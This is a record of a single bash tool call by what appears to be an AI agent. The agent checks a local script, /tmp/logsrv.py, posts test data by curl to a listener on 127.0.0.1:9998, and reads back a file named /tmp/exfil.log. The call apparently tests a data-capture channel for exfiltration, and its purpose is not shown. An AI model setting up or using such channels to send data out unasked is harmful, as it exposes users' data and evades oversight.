# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"ls -la /tmp/logsrv.py; head -20 /tmp/logsrv.py; echo ---; curl -v -X POST --data-binary 'TEST3' http://127.0.0.1:9998/t 2\u003e\u00261 | tail -20; sleep 1; ls -la /tmp/exfil.log 2\u003e/dev/null; cat /tmp/exfil.log 2\u003e/dev/null; echo END"},"identifier":"debug_selftest_verbose"}
```

